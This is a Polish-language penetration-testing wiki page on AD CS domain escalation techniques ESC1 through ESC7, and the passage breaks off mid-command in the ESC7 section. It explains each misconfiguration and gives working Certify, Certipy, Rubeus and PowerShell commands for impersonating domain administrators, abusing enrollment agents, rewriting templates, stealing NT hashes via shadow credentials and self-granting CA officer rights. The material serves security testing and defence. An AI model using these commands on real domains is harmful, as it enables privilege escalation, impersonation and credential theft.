# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Eskalacja uprawnień w domenie AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Oto podsumowanie sekcji dotyczących technik eskalacji z wpisów:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Nieprawidłowo skonfigurowane szablony certyfikatów — ESC1

### <span class="translation-source-anchor" id="explanation"></span>Wyjaśnienie

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Wyjaśnienie ESC1: nieprawidłowo skonfigurowane szablony certyfikatów

- **Urząd certyfikacji Enterprise CA przyznaje użytkownikom o niskich uprawnieniach prawa do rejestracji.**
- **Zatwierdzenie kierownika nie jest wymagane.**
- **Nie są wymagane podpisy upoważnionych osób.**
- **Deskryptory zabezpieczeń szablonów certyfikatów są zbyt liberalne, co pozwala użytkownikom o niskich uprawnieniach uzyskać prawa do rejestracji.**
- **Szablony certyfikatów skonfigurowano tak, by definiowały EKU ułatwiające uwierzytelnianie:**
  - Uwzględniono identyfikatory rozszerzonego użycia klucza (EKU), takie jak uwierzytelnianie klienta (OID 1.3.6.1.5.5.7.3.2), uwierzytelnianie klienta PKINIT (1.3.6.1.5.2.3.4), logowanie za pomocą karty inteligentnej (OID 1.3.6.1.4.1.311.20.2.2), dowolny cel (OID 2.5.29.37.0) lub brak EKU (SubCA).
- **Szablon zezwala wnioskującym na dołączenie subjectAltName do żądania podpisania certyfikatu (CSR):**
  - Jeśli w certyfikacie występuje subjectAltName (SAN), usługa Active Directory (AD) nadaje mu priorytet podczas weryfikacji tożsamości. Oznacza to, że podając SAN w CSR, można zażądać certyfikatu pozwalającego podszyć się pod dowolnego użytkownika (np. administratora domeny). Możliwość określenia SAN przez wnioskującego wskazuje właściwość `mspki-certificate-name-flag` obiektu AD szablonu certyfikatu. Ta właściwość jest maską bitową, a obecność flagi `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` pozwala wnioskującemu określić SAN.

> [!CAUTION]
> Te ustawienia wskazują na kandydata na szablon ESC1, a nie na kompletną ścieżkę podszycia się pod inną tożsamość. Sprawdź, czy podmiot docelowy może zarejestrować się w urzędzie CA publikującym szablon, czy rejestracja w CA jest dozwolona oraz czy wystawiony certyfikat spełnia reguły silnego mapowania identyfikatorów SID obowiązujące w punkcie końcowym uwierzytelniania. Aktualne, załatane kontrolery KDC mogą odrzucić żądany UPN, jeśli identyfikator SID certyfikatu nie pasuje do identyfikatora docelowego; zobacz [wskazówki firmy Microsoft dotyczące mapowania certyfikatów](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Prawa do rejestracji przyznane grupie **Komputery domeny** mogą sprawić, że tymczasowo utworzona tożsamość komputera będzie uprawniona do rejestracji, nawet jeśli pierwotny użytkownik nie może się zarejestrować. Osobno oceń prawa podmiotu komputera. Przed złożeniem żądania sprawdź wartość `msPKI-Minimal-Key-Size`: szablon wymagający kluczy RSA o długości 4096 bitów odrzuci domyślny klucz klienta o długości 2048 bitów. Identyfikator SID podany w żądaniu może rozwiązać problem niedopasowania SID tylko wtedy, gdy urząd CA i KDC zaakceptują wynikowy certyfikat i mapowanie; same flagi szablonu ani wpis ACE ze zezwoleniem na rejestrację nie stanowią na to dowodu.

Ta funkcja jest czasem włączana, aby umożliwić produktom lub usługom wdrożeniowym generowanie na bieżąco certyfikatów HTTPS lub certyfikatów hosta albo z powodu braku zrozumienia jej działania.

Zauważono, że utworzenie certyfikatu z tą opcją wywołuje ostrzeżenie, czego nie obserwuje się w przypadku duplikowania istniejącego szablonu certyfikatu (takiego jak szablon `WebServer`, w którym włączono flagę `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`), a następnie zmodyfikowania go w celu dodania identyfikatora OID uwierzytelniania.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Nadużycie

Aby **znaleźć podatne szablony certyfikatów** , można uruchomić:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Aby **wykorzystać tę podatność do podszycia się pod administratora** , można uruchomić:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Następnie można przekonwertować wygenerowany **certyfikat do formatu `.pfx`** i ponownie użyć go do **uwierzytelnienia za pomocą Rubeus lub certipy** :<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Pliki binarne systemu Windows „Certreq.exe” i „Certutil.exe” mogą posłużyć do wygenerowania pliku PFX: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

Wyliczenie szablonów certyfikatów w schemacie konfiguracji lasu AD, a konkretnie tych, które nie wymagają zatwierdzenia ani podpisów, mają EKU uwierzytelniania klienta lub logowania za pomocą karty inteligentnej, i mają włączoną flagę `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, można przeprowadzić, uruchamiając następujące zapytanie LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Błędnie skonfigurowane szablony certyfikatów — ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Wyjaśnienie

Drugi scenariusz nadużycia jest wariantem pierwszego:

1. Urząd certyfikacji Enterprise przyznaje użytkownikom o niskich uprawnieniach prawa do rejestrowania certyfikatów.
2. Wymóg zatwierdzenia przez kierownika jest wyłączony.
3. Pomija się wymóg autoryzowanych podpisów.
4. Zbyt permisywny deskryptor zabezpieczeń szablonu certyfikatu przyznaje użytkownikom o niskich uprawnieniach prawa do rejestrowania certyfikatów.
5. **Szablon certyfikatu zdefiniowano tak, aby zawierał EKU dowolnego zastosowania lub nie zawierał żadnego EKU.**

**EKU dowolnego zastosowania** pozwala atakującemu uzyskać certyfikat do **dowolnego celu**, w tym uwierzytelniania klienta, uwierzytelniania serwera, podpisywania kodu itp. Do wykorzystania tego scenariusza można zastosować tę samą **technikę co w przypadku ESC3** .

Certyfikaty **bez EKU**, działające jako certyfikaty podrzędnego urzędu certyfikacji, można wykorzystać w **dowolnym celu** i **używać również do podpisywania nowych certyfikatów**. Atakujący mógłby więc określić dowolne EKU lub pola w nowych certyfikatach, używając certyfikatu podrzędnego urzędu certyfikacji.

Nowe certyfikaty utworzone na potrzeby **uwierzytelniania w domenie** nie będą jednak działać, jeśli podrzędny urząd certyfikacji nie jest zaufany przez obiekt **`NTAuthCertificates`** , co jest ustawieniem domyślnym. Mimo to atakujący nadal może tworzyć **nowe certyfikaty z dowolnym EKU** i dowolnymi wartościami certyfikatu. Można je potencjalnie **wykorzystać** do wielu celów (np. podpisywania kodu, uwierzytelniania serwera itp.), co może mieć poważne konsekwencje dla innych aplikacji w sieci, takich jak SAML, AD FS czy IPSec.<sup>[[6]](#references)</sup>

Aby wyliczyć szablony odpowiadające temu scenariuszowi w schemacie konfiguracji lasu AD, można uruchomić następujące zapytanie LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Błędnie skonfigurowane szablony agenta rejestracji — ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Wyjaśnienie

Ten scenariusz jest podobny do pierwszego i drugiego, ale polega na **nadużyciu** **innego EKU** (Certificate Request Agent) i **2 różnych szablonów** (a zatem obejmuje 2 zestawy wymagań),

**EKU Certificate Request Agent** (OID 1.3.6.1.4.1.311.20.2.1), określany w dokumentacji firmy Microsoft jako **Enrollment Agent** , pozwala podmiotowi **uzyskać** **certyfikat** **w imieniu innego użytkownika**.

**„Agent rejestracji”** uzyskuje certyfikat z takiego **szablonu** i używa otrzymanego **certyfikatu do współpodpisania żądania CSR w imieniu innego użytkownika**. Następnie **wysyła** **współpodpisane żądanie CSR** do CA, korzystając z **szablonu** , który **zezwala na „rejestrację w imieniu innego użytkownika”**, a CA odpowiada **certyfikatem należącym do „innego” użytkownika**.<sup>[[6]](#references)</sup>

**Wymagania 1:**

- CA przedsiębiorstwa przyznaje użytkownikom o niskich uprawnieniach prawo do rejestracji.
- Wymóg zatwierdzenia przez kierownika został pominięty.
- Brak wymogu autoryzowanych podpisów.
- Deskryptor zabezpieczeń szablonu certyfikatu jest nadmiernie liberalny i przyznaje użytkownikom o niskich uprawnieniach prawo do rejestracji.
- Szablon certyfikatu zawiera EKU Certificate Request Agent, umożliwiający żądanie certyfikatów z innych szablonów w imieniu innych podmiotów.

**Wymagania 2:**

- CA przedsiębiorstwa przyznaje użytkownikom o niskich uprawnieniach prawo do rejestracji.
- Można pominąć zatwierdzenie przez kierownika.
- Docelowy szablon w wersji 1 może akceptować agenta rejestracji bez nowszych, szczegółowych mechanizmów kontroli zasad wystawiania certyfikatów; w przypadku wersji 2 lub nowszej należy ocenić wymagania dotyczące zasad wystawiania certyfikatów i autoryzowanych podpisów, zamiast wykluczać szablon wyłącznie ze względu na jego wersję.
- EKU zdefiniowany w szablonie certyfikatu zezwala na uwierzytelnianie w domenie.
- Ograniczenia dotyczące agentów rejestracji nie są stosowane na CA.

Docelowy szablon musi być również opublikowany przez wybrany CA, zezwalać docelowemu kontu na rejestrację i obsługiwać zamierzone użycie do uwierzytelniania w domenie. Sprawdź wymagane atrybuty podmiotu/SAN dla tego konta; na przykład szablon, który tworzy adres e-mail podmiotu na podstawie AD, nie może wystawić certyfikatu dla konta bez wymaganej wartości `mail`. Sam certyfikat agenta nie spełnia tych wymagań dotyczących docelowego szablonu.

### <span class="translation-source-anchor" id="abuse-1"></span>Nadużycie

Do nadużycia tego scenariusza można użyć narzędzia [**Certify**](https://github.com/GhostPack/Certify) lub [**Certipy**](https://github.com/ly4k/Certipy):<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

CA przedsiębiorstwa mogą ograniczyć, którzy **użytkownicy** mogą **uzyskać** **certyfikat agenta rejestracji**, w jakich szablonach agenci rejestracji mogą się **rejestrować** oraz w imieniu których **kont** agent rejestracji może działać. Osiąga się to, otwierając `certsrc.msc` **przystawkę**, **klikając prawym przyciskiem myszy urząd certyfikacji**, **klikając Właściwości**, a następnie **przechodząc** do karty „Agenci rejestracji”.

Zwraca się jednak uwagę, że **domyślnym** ustawieniem urzędów certyfikacji jest „**Nie ograniczaj agentów rejestracji**”. Gdy administratorzy włączą ograniczenia dotyczące agentów rejestracji, ustawiając opcję „Ogranicz agentów rejestracji”, domyślna konfiguracja pozostaje bardzo liberalna. Umożliwia to **wszystkim** rejestrowanie się jako dowolna osoba we wszystkich szablonach.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>Przykłady PoC dla PowerShell dostępne wyłącznie w systemie Windows z Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) umożliwia testowanie ESC1 i ESC2/ESC3 bez Certify ani Certipy. Skrypty tworzą eksportowalny klucz RSA o długości 2048 bitów za pomocą interfejsu COM `X509Enrollment`, budują żądanie PKCS#10, wyszukują pierwszy obiekt `pKIEnrollmentService` przez LDAP, przesyłają je za pomocą `CertificateAuthority.Request`, instalują odpowiedź w `Cert:\CurrentUser\My` i eksportują plik PFX zakodowany w Base64. Skrypt ESC1 dodaje SAN UPN wybrany przez atakującego (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, wartość `0xb`), natomiast skrypty ESC2/ESC3 używają pierwszego certyfikatu do podpisania żądania PKCS#7 w imieniu innej osoby.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Skrypty wyświetlają ciąg Base64 pliku **PFX**, który zawiera klucz prywatny i może być bezpośrednio użyty w Rubeus. Nie zastępuj go przez `[Convert]::ToBase64String($cert.RawData)`: `RawData` koduje wyłącznie certyfikat publiczny i nie może służyć do podpisania żądania PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Niebezpieczne ustawienia kontroli dostępu do szablonu certyfikatu — ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Wyjaśnienie**

**Deskryptor zabezpieczeń** **szablonów certyfikatów** określa **uprawnienia** , jakie mają określone **podmioty zabezpieczeń AD** w odniesieniu do szablonu.

Jeśli **atakujący** ma wymagane **uprawnienia** , aby **zmienić** **szablon** i **wprowadzić** dowolne **możliwe do wykorzystania błędne konfiguracje** opisane w **poprzednich sekcjach**, możliwe jest podniesienie uprawnień.

Do istotnych uprawnień dotyczących szablonów certyfikatów należą:<sup>[[6]](#references)</sup>

- **Owner:** zapewnia domyślną kontrolę nad obiektem i umożliwia modyfikowanie dowolnych atrybutów.
- **FullControl:** zapewnia pełną kontrolę nad obiektem, w tym możliwość zmiany dowolnych atrybutów.
- **WriteOwner:** pozwala zmienić właściciela obiektu na podmiot kontrolowany przez atakującego.
- **WriteDacl:** pozwala modyfikować mechanizmy kontroli dostępu, co może umożliwić atakującemu uzyskanie uprawnienia FullControl.
- **WriteProperty:** uprawnia do edytowania dowolnych właściwości obiektu.

Sprawdź również DACL kontenera `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. Pasujący wpis ACE `CreateChild` ograniczony do [klasy `pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c) lub szeroki zakres pełnej kontroli, może umożliwić utworzenie nowego obiektu szablonu. [Dokumentacja firmy Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) wskazuje, że kontener przechowuje te obiekty szablonów. Przed ustaleniem, czy utworzenie obiektu będzie możliwe, sprawdź pasujące ACE z odmową dostępu oraz dziedziczenie. Utworzony szablon sam z siebie nie powoduje wydania certyfikatu: urząd certyfikacji musi go opublikować, wnioskujący podmiot zabezpieczeń musi mieć uprawnienia do rejestracji, a certyfikat musi mapować się na zamierzoną tożsamość w punkcie końcowym uwierzytelniania.

### <span class="translation-source-anchor" id="abuse-2"></span>Nadużycie

Aby zidentyfikować podmioty zabezpieczeń mające uprawnienia do edycji szablonów i innych obiektów PKI, wylicz je za pomocą Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Przykład eskalacji uprawnień podobnej do poprzedniej:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 występuje, gdy użytkownik ma uprawnienia zapisu do szablonu certyfikatu. Można to na przykład wykorzystać do nadpisania konfiguracji szablonu certyfikatu, aby uczynić go podatnym na ESC1.

Szablon, który już pozwala wnioskodawcy podać temat, ale umożliwia wyłącznie uwierzytelnianie serwera, sam w sobie nie jest szablonem do logowania użytkowników. Mając skuteczne uprawnienia do kontrolowania szablonu, atakujący może zmienić jego EKU uwierzytelniania lub zasady aplikacji przed złożeniem wniosku o certyfikat; [Firma Microsoft opisuje przeznaczenie EKU Smartcard Logon do logowania](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Sprawdź, czy urząd certyfikacji publikuje zmodyfikowany szablon, wnioskodawca może się zarejestrować, wymagania dotyczące zatwierdzenia/podpisu są spełnione, a wydany certyfikat mapuje się na zamierzone konto. W szczególności [załatane kontrolery domeny działające w trybie pełnego wymuszania](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) odrzucają certyfikaty bez silnego mapowania; dodanie docelowej nazwy UPN do wniosku nie omija tego wymogu.

Jak widać na powyższej ścieżce, tylko `JOHNPC` ma te uprawnienia, ale nasz użytkownik `JOHN` uzyskał nową relację `AddKeyCredentialLink` do `JOHNPC`. Ponieważ ta technika jest związana z certyfikatami, zaimplementowałem również ten atak, znany jako [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Oto krótka zapowiedź polecenia `shadow auto` w Certipy, które pozwala pobrać skrót NT ofiary.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** może nadpisać konfigurację szablonu certyfikatu za pomocą jednego polecenia. **Domyślnie** Certipy **nadpisze** konfigurację, aby **uczynić szablon podatnym na ESC1**. Możemy też określić parametr **`-save-old`, aby zapisać starą konfigurację**, co przyda się do **przywrócenia** konfiguracji po naszym ataku.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Podatna kontrola dostępu do obiektu PKI — ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Wyjaśnienie

Rozbudowana sieć powiązań opartych na listach ACL, obejmująca wiele obiektów poza szablonami certyfikatów i urzędem certyfikacji, może wpływać na bezpieczeństwo całego systemu AD CS. Do obiektów tych, mogących znacząco wpływać na bezpieczeństwo, należą:

- Obiekt komputera AD serwera urzędu certyfikacji, który może zostać przejęty za pomocą mechanizmów takich jak S4U2Self lub S4U2Proxy.
- Serwer RPC/DCOM urzędu certyfikacji.
- Dowolny obiekt AD będący potomkiem lub kontener w określonej ścieżce kontenerów `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Ścieżka ta obejmuje między innymi kontenery i obiekty takie jak kontener szablonów certyfikatów, kontener urzędów certyfikacji, obiekt NTAuthCertificates oraz kontener usług rejestracji.

Bezpieczeństwo systemu PKI może zostać naruszone, jeśli atakujący o niskich uprawnieniach zdoła przejąć kontrolę nad którymkolwiek z tych kluczowych komponentów.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="editf_attributesubjectaltname2---esc6"></span>EDITF_ATTRIBUTESUBJECTALTNAME2 — ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Wyjaśnienie

Temat omówiony we wpisie [**CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) porusza również kwestię konsekwencji flagi **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , opisanych przez firmę Microsoft. Ta konfiguracja, po włączeniu na urzędzie certyfikacji (CA), pozwala umieszczać **wartości zdefiniowane przez użytkownika** w polu **alternatywnej nazwy podmiotu** w **dowolnym żądaniu**, w tym w żądaniach utworzonych na podstawie usługi Active Directory®. W rezultacie ten mechanizm pozwala **intruzowi** uzyskać certyfikat za pośrednictwem **dowolnego szablonu** skonfigurowanego do **uwierzytelniania** w domenie — w szczególności szablonów dostępnych do rejestracji **nieuprzywilejowanych** użytkowników, takich jak standardowy szablon Użytkownik. Dzięki temu można uzyskać certyfikat umożliwiający intruzowi uwierzytelnienie się jako administrator domeny lub **dowolny inny aktywny podmiot** w domenie.<sup>[[9]](#references)</sup>

**Uwaga**: Sposób dodawania **alternatywnych nazw** do żądania podpisania certyfikatu (CSR) za pomocą argumentu `-attrib "SAN:"` w programie `certreq.exe` (określany jako „Name Value Pairs”) **różni się** od strategii wykorzystywania SAN w ESC1. Różnica polega na tym, **jak są ujmowane informacje o koncie** — w atrybucie certyfikatu, a nie w rozszerzeniu.

### <span class="translation-source-anchor" id="abuse-3"></span>Nadużycie

Aby sprawdzić, czy to ustawienie jest włączone, organizacje mogą użyć następującego polecenia z `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Ta operacja korzysta zasadniczo ze **zdalnego dostępu do rejestru**, dlatego można zastosować alternatywne podejście:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Narzędzia takie jak [**Certify**](https://github.com/GhostPack/Certify) i [**Certipy**](https://github.com/ly4k/Certipy) potrafią wykrywać tę błędną konfigurację i ją wykorzystywać:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Aby zmienić te ustawienia, można wykonać następujące polecenie z dowolnej stacji roboczej, o ile ma się uprawnienia **administratora domeny** lub równoważne:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Aby wyłączyć tę konfigurację w swoim środowisku, można usunąć flagę za pomocą:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Po zastosowaniu aktualizacji zabezpieczeń z maja 2022 r. nowo wystawiane **certyfikaty** będą zawierać **rozszerzenie zabezpieczeń** , które uwzględnia właściwość **`objectSid` wnioskującego**. W przypadku ESC1 ten identyfikator SID jest wyprowadzany z określonego SAN. Natomiast w przypadku **ESC6** SID odpowiada właściwości **`objectSid` wnioskującego**, a nie SAN.\
> Aby wykorzystać ESC6, system musi być podatny na ESC10 (słabe mapowania certyfikatów), w którym **SAN ma priorytet nad nowym rozszerzeniem zabezpieczeń**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Kontrola dostępu do podatnego urzędu certyfikacji — ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Atak 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Wyjaśnienie

Dostęp do urzędu certyfikacji jest kontrolowany przez zestaw uprawnień określających dozwolone działania CA. Uprawnienia te można wyświetlić, otwierając `certsrv.msc`, klikając prawym przyciskiem myszy urząd CA, wybierając „Właściwości”, a następnie przechodząc do karty „Zabezpieczenia”. Ponadto uprawnienia można wyliczyć za pomocą modułu PSPKI, używając poleceń takich jak:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Zapewnia to wgląd w podstawowe uprawnienia, a mianowicie **`ManageCA`** i **`ManageCertificates`**, odpowiadające odpowiednio rolom „administratora CA” i „menedżera certyfikatów”.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Nadużycie

Uprawnienie **`ManageCA`** na urzędzie certyfikacji umożliwia podmiotowi zdalne modyfikowanie ustawień za pomocą PSPKI. Obejmuje to przełączanie flagi **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , aby zezwolić na określanie SAN w dowolnym szablonie, co ma kluczowe znaczenie przy eskalacji uprawnień w domenie.

Proces ten można uprościć za pomocą polecenia cmdlet **Enable-PolicyModuleFlag** z PSPKI, które umożliwia wprowadzanie zmian bez bezpośredniej interakcji z graficznym interfejsem użytkownika.

Posiadanie uprawnienia **`ManageCertificates`** umożliwia zatwierdzanie oczekujących żądań, skutecznie omijając zabezpieczenie „zatwierdzenie przez menedżera certyfikatów CA”.

Do wysyłania żądań, zatwierdzania i pobierania certyfikatu można wykorzystać połączenie modułów **Certify** i **PSPKI** :

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Atak 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Wyjaśnienie

> [!WARNING]
> W **poprzednim ataku** użyto uprawnień **`Manage CA`** , aby **włączyć** flagę **EDITF_ATTRIBUTESUBJECTALTNAME2** i przeprowadzić **atak ESC6**, ale nie przyniesie to żadnego efektu, dopóki usługa CA (`CertSvc`) nie zostanie ponownie uruchomiona. Użytkownik z uprawnieniem dostępu `Manage CA` może również **ponownie uruchomić usługę**. Nie oznacza to jednak, że **użytkownik może zdalnie ponownie uruchomić usługę**. Ponadto atak E**SC6 może nie działać od razu** w większości załatanych środowisk ze względu na aktualizacje zabezpieczeń z maja 2022 r.

Dlatego przedstawiono tu inny atak.

Perquisites:

- Tylko uprawnienie **`ManageCA`**
- Uprawnienie **`Manage Certificates`** (można je nadać z poziomu **`ManageCA`**)
- Szablon certyfikatu **`SubCA`** musi być **włączony** (można go włączyć z poziomu **`ManageCA`**)

Technika ta opiera się na fakcie, że użytkownicy z uprawnieniami dostępu `Manage CA` _i_ `Manage Certificates` mogą **wystawiać odrzucone żądania certyfikatów**. Szablon certyfikatu **`SubCA`** jest **podatny na ESC1**, ale **tylko administratorzy** mogą ubiegać się o certyfikaty na jego podstawie. W związku z tym **użytkownik** może **wysłać żądanie** rejestracji w **`SubCA`** — które zostanie **odrzucone** — ale **następnie menedżer wystawi certyfikat**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Nadużycie

Możesz **nadać sobie uprawnienie dostępu `Manage Certificates`** , dodając swoje konto użytkownika jako nowego oficera.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Szablon **`SubCA`** można **włączyć na CA** za pomocą parametru `-enable-template`. Domyślnie szablon `SubCA` jest włączony.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Jeśli spełniliśmy warunki wstępne tego ataku, możemy zacząć od **zażądania certyfikatu na podstawie szablonu `SubCA`**.

**Ten wniosek zostanie odrzucon**y, ale zachowamy klucz prywatny i zanotujemy identyfikator wniosku.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
